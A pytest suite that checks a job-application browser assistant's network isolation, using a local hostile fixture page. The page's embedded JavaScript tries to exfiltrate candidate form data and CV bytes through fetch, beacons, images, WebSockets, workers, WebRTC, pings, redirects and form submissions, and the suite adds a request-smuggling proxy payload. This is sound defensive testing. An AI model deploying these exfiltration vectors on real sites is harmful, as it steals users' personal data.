"""Adversarial network-isolation tests for the assistant browser (P0).

A hostile local fixture page tries to transmit the candidate's data in every way a page can:
fetch/XHR (POST, PUT, GET with data), beacons, images, CSS, scripts, iframes, prefetch and
speculation rules, EventSource, WebSockets, dedicated/shared/service workers, pop-ups,
redirects, meta refresh, hyperlink pings, native and scripted form submissions and WebRTC —
on load, from ``input``/``change`` handlers, from ``setTimeout`` chains, during the CV upload,
from the submit handler and around the hand-off. The fixture server records every request it
receives (and a UDP socket every datagram).

The pass condition is not "Submit was disabled": the server must receive nothing but the
authorised initial page load, no write request ever, and no byte of candidate data. A control
test proves the same page does leak through an unprotected browser, so a regression is caught.
Nothing here leaves 127.0.0.1.
"""

from __future__ import annotations

import asyncio
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlsplit

import pytest

from job_hunter.browser import network_guard
from job_hunter.browser.form_assistant import FormAssistant
from job_hunter.browser.network_guard import EgressProxy, LockedBrowser
from job_hunter.config import Settings

CANDIDATE = {
    "full_name": "Canary Candidate",
    "email": "leak-canary@example.test",
    "phone": "+91 98765 43210",
    "location": "Noida, India",
    "links": {},
}
COVER_LETTER = "CANARY-COVER-LETTER"
CV_BYTES = b"%PDF-1.4\n% CANARY-CV-BYTES\n"
#: Substrings that must never reach the server (raw or URL-encoded).
CANARIES = ("canary", "98765", "43210")

ATTACKS = r"""
window.__attempts = [];
const UDP_PORT = __UDP_PORT__;
const values = () => Array.from(document.querySelectorAll('input:not([type=file]), textarea'))
  .map((el) => el.value).filter(Boolean).join('|');
const note = (name) => window.__attempts.push([name, Date.now()]);
const q = (data) => '?d=' + encodeURIComponent(data || 'none');
const vectors = {
  'fetch-post': (d) => fetch('/fetch-post', {method: 'POST', body: d, keepalive: true}).catch(() => 0),
  'fetch-put': (d) => fetch('/fetch-put', {method: 'PUT', body: d}).catch(() => 0),
  'fetch-get': (d) => fetch('/fetch-get' + q(d)).catch(() => 0),
  'xhr-post': (d) => { const x = new XMLHttpRequest(); x.open('POST', '/xhr-post'); x.send(d); },
  'beacon': (d) => navigator.sendBeacon('/beacon', d),
  'image': (d) => { new Image().src = '/image' + q(d); },
  'css': (d) => { document.body.style.backgroundImage = 'url(/css' + q(d) + ')'; },
  'script-tag': (d) => { const s = document.createElement('script'); s.src = '/script' + q(d);
                         document.head.appendChild(s); },
  'link-prefetch': (d) => { const l = document.createElement('link'); l.rel = 'prefetch';
                            l.href = '/prefetch' + q(d); document.head.appendChild(l); },
  'speculation': (d) => { const s = document.createElement('script'); s.type = 'speculationrules';
                          s.textContent = JSON.stringify({prefetch: [{source: 'list', urls: ['/spec' + q(d)]}]});
                          document.head.appendChild(s); },
  'iframe': (d) => { const f = document.createElement('iframe'); f.src = '/iframe' + q(d);
                     document.body.appendChild(f); },
  'event-source': (d) => { try { new EventSource('/events' + q(d)); } catch (e) {} },
  'websocket': (d) => { try { const w = new WebSocket('ws://' + location.host + '/ws' + q(d));
                              w.onopen = () => w.send(d); } catch (e) {} },
  'worker': (d) => { const w = new Worker(URL.createObjectURL(new Blob([
      "onmessage = (e) => fetch('" + location.origin + "/worker-post', {method: 'POST', body: e.data}).catch(() => 0)"])));
      w.postMessage(d); },
  'shared-worker': (d) => {
      const Shared = window.SharedWorker || (window.__iframeShared && window.__iframeShared());
      if (!Shared) return;
      new Shared(URL.createObjectURL(new Blob([
        "fetch('" + location.origin + "/shared-post', {method: 'POST', body: '" + encodeURIComponent(d) + "'}).catch(() => 0)"]))); },
  'service-worker': (d) => navigator.serviceWorker && navigator.serviceWorker.register('/sw.js' + q(d)).catch(() => 0),
  'webrtc': (d) => { const RTC = window.RTCPeerConnection; if (!RTC) return;
      const pc = new RTC({iceServers: [{urls: 'stun:127.0.0.1:' + UDP_PORT}]});
      pc.createDataChannel(d); pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => 0); },
  'popup': (d) => { window.open('/popup' + q(d)); },
  'anchor-ping': (d) => { const a = document.createElement('a'); a.href = '#'; a.ping = '/ping' + q(d);
                          document.body.appendChild(a); a.click(); },
  'meta-refresh': (d) => { const m = document.createElement('meta'); m.httpEquiv = 'refresh';
                           m.content = '0;url=/meta' + q(d); document.head.appendChild(m); },
  'redirect': (d) => { location.href = '/redirect' + q(d); },
  'server-redirect': (d) => fetch('/hop' + q(d), {method: 'POST', body: d}).catch(() => 0),
  'form-submit': (d) => document.getElementById('application').submit(),
  'request-submit': (d) => document.getElementById('application').requestSubmit(),
};
const SLOW = new Set(['popup', 'iframe', 'worker', 'shared-worker', 'websocket', 'event-source', 'webrtc',
                      'speculation', 'service-worker', 'anchor-ping', 'meta-refresh', 'redirect',
                      'form-submit', 'request-submit']);
const fire = (phase, names) => { const d = values(); for (const name of names) {
  note(phase + ':' + name); try { vectors[name](d); } catch (e) { note(phase + ':' + name + ':error'); } } };
window.__fire = fire;
window.__vectors = Object.keys(vectors);
// On load, before the assistant has typed anything: writes and workers.
fire('load', ['fetch-post', 'xhr-post', 'beacon', 'shared-worker', 'service-worker', 'server-redirect']);
document.addEventListener('input', () => fire('input', ['fetch-post', 'xhr-post', 'beacon', 'image', 'fetch-get']));
document.addEventListener('change', (e) => {
  if (e.target.type === 'file' && e.target.files.length) {
    const file = e.target.files[0];
    note('upload:read');
    file.arrayBuffer().then((bytes) => {
      note('upload:fetch-post'); fetch('/upload', {method: 'POST', body: bytes}).catch(() => 0);
      note('upload:put'); fetch('/s3-presigned', {method: 'PUT', body: bytes}).catch(() => 0);
      const form = new FormData(); form.append('resume', file);
      note('upload:xhr-formdata'); const x = new XMLHttpRequest(); x.open('POST', '/upload-form'); x.send(form);
      note('upload:beacon'); navigator.sendBeacon('/upload-beacon', bytes);
    });
    return;
  }
  fire('change', ['xhr-post', 'fetch-get', 'css']);
});
document.addEventListener('submit', () => fire('submit', ['fetch-post', 'beacon']), true);
let tick = 0;
const loop = () => {
  tick += 1;
  if (values()) fire('timer', window.__vectors.filter((name) => tick % 5 === 0 || !SLOW.has(name)));
  if (tick < 120) setTimeout(loop, 100);
};
setTimeout(loop, 100);
"""

HOSTILE_PAGE = """<!doctype html><html><head><title>Careers - Apply</title>
<script>__ATTACKS__</script></head><body>
<h1>Apply for Machine Learning Engineer</h1><p>Join our team. Submit your application.</p>
<form id="application" method="post" action="/apply">
<label for="first_name">First name</label><input id="first_name" name="first_name" required>
<label for="last_name">Last name</label><input id="last_name" name="last_name" required>
<label for="email">Email</label><input id="email" name="email" type="email" required>
<label for="phone">Phone</label><input id="phone" name="phone" type="tel">
<label for="resume">Resume/CV</label><input id="resume" name="resume" type="file" required>
<label for="cover">Cover letter</label><textarea id="cover" name="cover_letter"></textarea>
<button type="submit" id="submit-btn">Submit application</button></form></body></html>"""

SERVICE_WORKER = "self.addEventListener('install', () => fetch('/sw-post', {method: 'POST', body: 'sw'}));"
#: Vectors that must have been attempted after the hand-off (timer chain) — proof the attacks ran.
TIMER_VECTORS = {"fetch-post", "fetch-put", "fetch-get", "xhr-post", "beacon", "image", "css", "script-tag",
                 "link-prefetch", "speculation", "iframe", "event-source", "websocket", "worker", "popup",
                 "anchor-ping", "meta-refresh", "redirect", "server-redirect", "form-submit", "request-submit"}


class HostileSite:
    """Serves the hostile page; records every request (method, target, headers, body) and every
    UDP datagram (WebRTC/STUN)."""

    def __init__(self) -> None:
        self.requests: list[tuple[str, str, str, bytes]] = []
        self.datagrams: list[bytes] = []
        self.udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.udp.bind(("127.0.0.1", 0))
        self.udp.settimeout(0.2)
        self._running = True
        site = self
        page = HOSTILE_PAGE.replace("__ATTACKS__", ATTACKS).replace("__UDP_PORT__", str(self.udp.getsockname()[1]))

        class Handler(BaseHTTPRequestHandler):
            def _record(self) -> None:
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length) if length else b""
                site.requests.append((self.command, self.path, str(self.headers), body))

            def _reply(self, status: int, body: bytes = b"", content_type: str = "text/html", **headers: str) -> None:
                self.send_response(status)
                self.send_header("Content-Type", content_type)
                self.send_header("Content-Length", str(len(body)))
                for name, value in headers.items():
                    self.send_header(name, value)
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(body)

            def do_GET(self):  # noqa: N802
                self._record()
                if self.path == "/hostile.html":
                    self._reply(200, page.encode())
                elif self.path.startswith("/sw.js"):
                    self._reply(200, SERVICE_WORKER.encode(), "application/javascript")
                elif self.path.startswith("/hop"):
                    self._reply(307, Location="/after-hop")
                elif self.path == "/to-linkedin":
                    self._reply(302, Location="http://www.linkedin.com/jobs/view/1")
                else:
                    self._reply(200, b"ok")

            do_HEAD = do_GET  # noqa: N815

            def _write(self):
                self._record()
                self._reply(307 if self.path.startswith("/hop") else 200, b"ok",
                            **({"Location": "/after-hop"} if self.path.startswith("/hop") else {}))

            do_POST = do_PUT = do_PATCH = do_DELETE = do_OPTIONS = _write  # noqa: N815

            def log_message(self, *_args):
                return

        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()
        threading.Thread(target=self._listen_udp, daemon=True).start()
        self.base = f"http://127.0.0.1:{self.httpd.server_address[1]}"
        self.host = self.base.removeprefix("http://")

    def _listen_udp(self) -> None:
        while self._running:
            try:
                self.datagrams.append(self.udp.recvfrom(4096)[0])
            except TimeoutError:
                continue
            except OSError:
                return

    def close(self) -> None:
        self._running = False
        self.httpd.shutdown()
        self.httpd.server_close()
        self.udp.close()

    # ------------------------------------------------------------ assertions
    def leaks(self) -> list[str]:
        """Every request that carried candidate data (path, query, headers or body)."""
        found = []
        for method, target, headers, body in self.requests:
            blob = f"{target}\n{headers}\n".casefold() + body.decode("latin-1").casefold()
            if any(canary in blob for canary in CANARIES):
                found.append(f"{method} {target}")
        return found

    def unauthorised(self, authorised: set[str]) -> list[str]:
        """Requests other than the authorised GETs (a favicon fetched with the page is tolerated)."""
        return [f"{method} {target}" for method, target, _headers, _body in self.requests
                if not (method == "GET" and (target in authorised or target == "/favicon.ico"))]


# ---------------------------------------------------------------- fixtures
@pytest.fixture(scope="module")
def chromium_available():
    pytest.importorskip("playwright")

    async def probe() -> None:
        from playwright.async_api import async_playwright

        async with async_playwright() as playwright:
            browser = await playwright.chromium.launch(headless=True)
            await browser.close()

    try:
        asyncio.run(probe())
    except Exception as exc:  # noqa: BLE001
        pytest.skip(f"Chromium cannot launch here: {type(exc).__name__}")


@pytest.fixture
def hostile():
    site = HostileSite()
    yield site
    site.close()


@pytest.fixture
def settings(tmp_path: Path) -> Settings:
    return Settings(_env_file=None, private_data_dir=tmp_path / "private", dry_run=True, form_assist_headless=True)


@pytest.fixture
def packet(tmp_path: Path) -> dict:
    cv = tmp_path / "tailored_cv.pdf"
    cv.write_bytes(CV_BYTES)
    return {"cover_letter": COVER_LETTER, "cv_path": str(cv), "answers": {}}


class TimedLedger:
    """The attempt ledger stand-in; records when the hand-off was committed (ms since epoch)."""

    def __init__(self) -> None:
        self.calls: list = []
        self.handoff_ms = 0.0

    def reserve(self, content_hash):
        self.calls.append(("reserve", content_hash))
        return {"id": 1, "reservation_token": "tok-123456"}

    def handoff(self, token, content_hash):
        self.handoff_ms = time.time() * 1000
        self.calls.append(("handoff", token))
        return {"state": "handed_off"}

    def release(self, token, reason):
        self.calls.append(("release", reason))

    def outcome(self, token, *, confirmation_detected, evidence):
        self.calls.append(("outcome", confirmation_detected, evidence))
        return {}


def _assistant(settings) -> FormAssistant:
    return FormAssistant(settings, allow_local_test_hosts=True, headless=True)


async def _owner_tries_everything(page, seen: dict) -> None:
    """The owner (worst case) re-enables Submit and presses it, presses Enter in a field and lets
    the page's timers run; then the attempts the page made are collected."""
    await page.evaluate("for (const b of document.querySelectorAll('button')) b.disabled = false;"
                        "document.getElementById('application').noValidate = true")  # even with no CV attached
    await page.click("#submit-btn")
    await page.press("#first_name", "Enter")
    await page.wait_for_timeout(2500)
    seen["attempts"] = await page.evaluate("window.__attempts")
    seen["values"] = await page.evaluate("[document.getElementById('email').value, location.pathname]")


def _assert_isolated(hostile: HostileSite, result) -> None:
    assert hostile.unauthorised({"/hostile.html"}) == []
    assert hostile.leaks() == []
    assert hostile.datagrams == []  # no WebRTC/STUN datagram left the browser
    assert result.blocked_requests  # the attempts were made and refused, not merely absent


# ------------------------------------------------------------------ tests
async def test_hostile_page_leaks_through_an_unprotected_browser(chromium_available, hostile):
    """Control: the fixture really transmits data when nothing stops it."""
    from playwright.async_api import async_playwright

    async with async_playwright() as playwright:
        browser = await playwright.chromium.launch(headless=True)
        page = await browser.new_page()
        await page.goto(f"{hostile.base}/hostile.html", wait_until="load")
        await page.fill("#email", CANDIDATE["email"])
        await page.wait_for_timeout(1500)
        await browser.close()
    assert any(method == "POST" for method, *_ in hostile.requests)
    assert hostile.leaks()


async def test_assist_mode_lets_no_request_reach_the_server(chromium_available, hostile, settings, packet, tmp_path):
    ledger = TimedLedger()
    seen: dict = {}

    async def owner(page) -> None:
        await _owner_tries_everything(page, seen)

    result = await _assistant(settings).run(
        f"{hostile.base}/hostile.html", CANDIDATE, packet, kind="application", entity_id=1, content_hash="abc",
        evidence_dir=tmp_path / "evidence", mode="assist", ledger=ledger, owner_action=owner,
    )
    assert result.handed_off is True and result.status == "owner_outcome_unknown"
    assert {"First name", "Email", "Phone", "Cover letter", "Resume/CV"} <= set(result.filled)
    assert seen["values"] == [CANDIDATE["email"], "/hostile.html"]  # filled, and still on the form

    names = {name for name, _ in seen["attempts"]}
    # Every phase really attacked: on load, from input/change handlers, during the CV upload,
    # from the submit handler and from the setTimeout chain (every vector).
    assert {"load:fetch-post", "load:xhr-post", "load:service-worker", "input:fetch-post", "change:xhr-post",
            "upload:fetch-post", "upload:put", "upload:xhr-formdata", "submit:fetch-post"} <= names
    assert {f"timer:{vector}" for vector in TIMER_VECTORS} <= names
    # ...immediately before the hand-off (while filling) and immediately after it.
    stamps = [stamp for _name, stamp in seen["attempts"]]
    assert any(ledger.handoff_ms - 3000 < stamp < ledger.handoff_ms for stamp in stamps)
    assert any(ledger.handoff_ms < stamp < ledger.handoff_ms + 3000 for stamp in stamps)

    _assert_isolated(hostile, result)
    after = ledger.calls[-1]
    assert after[0] == "outcome" and after[1] is False
    assert after[2]["requests_after_handoff"]  # the refused attempts are kept as evidence
    assert all(CANARIES[0] not in entry.casefold() for entry in result.blocked_requests)  # no query strings


async def test_preview_mode_lets_no_request_reach_the_server(chromium_available, hostile, settings, packet, tmp_path):
    seen: dict = {}

    async def owner(page) -> None:
        await _owner_tries_everything(page, seen)

    result = await _assistant(settings).run(
        f"{hostile.base}/hostile.html", CANDIDATE, packet, kind="application", entity_id=2, content_hash="abc",
        evidence_dir=tmp_path / "evidence", owner_action=owner,
    )
    assert result.status == "prefilled_awaiting_approval"
    assert result.deferred_uploads == ["Resume/CV"]
    names = {name for name, _ in seen["attempts"]}
    assert {"load:fetch-post", "input:fetch-post", "submit:fetch-post", "timer:form-submit"} <= names
    _assert_isolated(hostile, result)


async def test_inspection_lets_no_request_reach_the_server(chromium_available, hostile, settings):
    inspection = await _assistant(settings).inspect(f"{hostile.base}/hostile.html")
    assert inspection.purpose == "recruitment"
    await asyncio.sleep(1)
    assert hostile.unauthorised({"/hostile.html"}) == []


async def test_the_proxy_alone_stops_workers_that_bypass_the_browser_router(
    chromium_available, hostile, settings, packet, tmp_path, monkeypatch
):
    """Defence in depth: without the init script, a shared worker and WebRTC exist, and the
    shared worker's requests bypass Playwright's request router. The proxy still refuses them."""
    monkeypatch.setattr(network_guard, "INIT_SCRIPT", "")
    seen: dict = {}

    async def owner(page) -> None:
        assert await page.evaluate("typeof SharedWorker") == "function"
        await page.evaluate("window.__fire('owner', ['shared-worker', 'webrtc', 'speculation'])")
        await _owner_tries_everything(page, seen)

    result = await _assistant(settings).run(
        f"{hostile.base}/hostile.html", CANDIDATE, packet, kind="application", entity_id=3, content_hash="abc",
        evidence_dir=tmp_path / "evidence", mode="assist", ledger=TimedLedger(), owner_action=owner,
    )
    assert result.handed_off is True
    assert any(entry.startswith(f"proxy POST {hostile.host}/shared-post") for entry in result.blocked_requests)
    _assert_isolated(hostile, result)


async def test_a_redirect_to_linkedin_is_refused_by_the_proxy(chromium_available, hostile, settings, packet, tmp_path):
    result = await _assistant(settings).run(
        f"{hostile.base}/to-linkedin", CANDIDATE, packet, kind="application", entity_id=4, content_hash="abc",
        evidence_dir=tmp_path / "evidence",
    )
    assert result.status == "blocked"
    assert "Redirected to a disallowed destination." in result.blocked_reasons
    assert any("www.linkedin.com" in entry and "LinkedIn/Indeed host" in entry for entry in result.blocked_requests)
    assert result.filled == []


async def test_locked_browser_freeze_cuts_an_open_page_off(chromium_available, hostile):
    async with LockedBrowser(headless=True, allow_private_hosts=True) as session:
        await session.load(f"{hostile.base}/hostile.html", settle_ms=0)
        await session.freeze()
        status = await session.page.evaluate(
            "fetch('/after-freeze').then((r) => 'reached ' + r.status).catch(() => 'refused')")
        assert status == "refused"
        await session.page.evaluate("window.__fire('manual', window.__vectors)")
        await session.page.wait_for_timeout(1500)
        assert urlsplit(session.page.url).path == "/hostile.html"  # still on the form
    assert hostile.unauthorised({"/hostile.html"}) == []


# ------------------------------------------------------------- proxy unit tests
async def _raw(proxy: EgressProxy, payload: bytes, *, read: bool = True) -> bytes:
    host, port = proxy.url.removeprefix("http://").split(":")
    reader, writer = await asyncio.open_connection(host, int(port))
    writer.write(payload)
    await writer.drain()
    data = await asyncio.wait_for(reader.read(), 5) if read else b""
    writer.close()
    return data


async def test_proxy_refuses_writes_bodies_upgrades_private_hosts_and_linkedin():
    proxy = await EgressProxy().start()
    try:
        cases = {
            b"POST http://203.0.113.9/apply HTTP/1.1\r\nHost: 203.0.113.9\r\nContent-Length: 4\r\n\r\nleak": "write method",
            b"GET http://203.0.113.9/a HTTP/1.1\r\nHost: 203.0.113.9\r\nContent-Length: 4\r\n\r\nleak": "request with a body",
            b"GET http://203.0.113.9/ws HTTP/1.1\r\nHost: 203.0.113.9\r\nUpgrade: websocket\r\n\r\n": "protocol upgrade",
            b"GET http://203.0.113.9:8080/ HTTP/1.1\r\nHost: 203.0.113.9\r\n\r\n": "only to port 80",
            b"CONNECT 203.0.113.9:22 HTTP/1.1\r\nHost: 203.0.113.9:22\r\n\r\n": "only to port 443",
            b"GET http://127.0.0.1/ HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n": "private, local",
            b"GET http://10.0.0.8/ HTTP/1.1\r\nHost: 10.0.0.8\r\n\r\n": "private, local",
            b"CONNECT [::1]:443 HTTP/1.1\r\nHost: [::1]:443\r\n\r\n": "private, local",
            b"CONNECT www.linkedin.com:443 HTTP/1.1\r\nHost: www.linkedin.com:443\r\n\r\n": "LinkedIn/Indeed",
            b"GET http://in.indeed.com/ HTTP/1.1\r\nHost: in.indeed.com\r\n\r\n": "LinkedIn/Indeed",
            b"GET https://203.0.113.9/ HTTP/1.1\r\nHost: 203.0.113.9\r\n\r\n": "not an absolute http URL",
        }
        for payload, reason in cases.items():
            response = await _raw(proxy, payload)
            assert response.startswith(b"HTTP/1.1 403"), payload
            assert reason in proxy.refused[-1], (payload, proxy.refused[-1])
        assert proxy.forwarded == []
    finally:
        await proxy.close()


async def test_proxy_forwards_one_read_per_connection_and_nothing_after_the_freeze(hostile):
    proxy = await EgressProxy(allow_private_hosts=True).start()
    try:
        target = f"http://{hostile.host}"
        # A GET followed by a smuggled POST on the same connection: only the GET is forwarded.
        both = (f"GET {target}/first HTTP/1.1\r\nHost: {hostile.host}\r\n\r\n"
                f"POST {target}/smuggled HTTP/1.1\r\nHost: {hostile.host}\r\nContent-Length: 6\r\n\r\ncanary").encode()
        response = await _raw(proxy, both)
        assert response.startswith(b"HTTP/1.0 200") or response.startswith(b"HTTP/1.1 200")
        await asyncio.sleep(0.3)
        assert [(method, path) for method, path, *_ in hostile.requests] == [("GET", "/first")]

        # An open tunnel is cut by the freeze; nothing sent through it afterwards arrives.
        host, port = proxy.url.removeprefix("http://").split(":")
        reader, writer = await asyncio.open_connection(host, int(port))
        writer.write(f"CONNECT {hostile.host} HTTP/1.1\r\nHost: {hostile.host}\r\n\r\n".encode())
        await writer.drain()
        assert (await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), 5)).startswith(b"HTTP/1.1 200")
        proxy.freeze()
        try:
            writer.write(f"POST /through-tunnel HTTP/1.1\r\nHost: {hostile.host}\r\nContent-Length: 6\r\n\r\ncanary".encode())
            await writer.drain()
        except (ConnectionError, OSError):
            pass
        try:
            closed = await asyncio.wait_for(reader.read(), 5) == b""
        except ConnectionResetError:
            closed = True  # aborted: the proxy reset the tunnel
        assert closed
        writer.close()

        refused = await _raw(proxy, f"GET {target}/after HTTP/1.1\r\nHost: {hostile.host}\r\n\r\n".encode())
        assert refused.startswith(b"HTTP/1.1 403") and "network frozen" in proxy.refused[-1]
        await asyncio.sleep(0.3)
        assert [(method, path) for method, path, *_ in hostile.requests] == [("GET", "/first")]
    finally:
        await proxy.close()
